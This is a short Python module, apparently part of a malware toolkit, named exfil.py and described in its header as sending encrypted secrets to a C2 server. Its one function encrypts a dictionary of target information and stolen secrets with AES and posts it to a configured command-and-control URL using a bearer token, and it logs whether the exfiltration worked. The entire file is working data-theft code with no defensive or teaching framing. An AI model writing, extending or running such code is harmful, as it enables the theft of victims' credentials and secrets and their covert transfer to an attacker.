# exfil.py - Send encrypted secrets to C2 server
import requests
import json
from crypto_utils import encrypt_json
from config import C2_URL, AUTH_TOKEN, AES_KEY

def exfiltrate(payload, logger):
    """
    payload: dict containing target_info and secrets
    Returns True on success, False on failure
    """
    # Encrypt the whole payload
    encrypted = encrypt_json(payload, AES_KEY)
    
    # Prepare HTTP request
    headers = {
        "Authorization": f"Bearer {AUTH_TOKEN}",
        "Content-Type": "application/json"
    }
    body = {
        "encrypted_data": encrypted
    }
    try:
        response = requests.post(C2_URL, json=body, headers=headers, timeout=30)
        if response.status_code == 200:
            logger.info("Exfiltration successful")
            return True
        else:
            logger.error(f"Exfiltration failed with status {response.status_code}: {response.text}")
            return False
    except Exception as e:
        logger.error(f"Exfiltration error: {e}")
        return False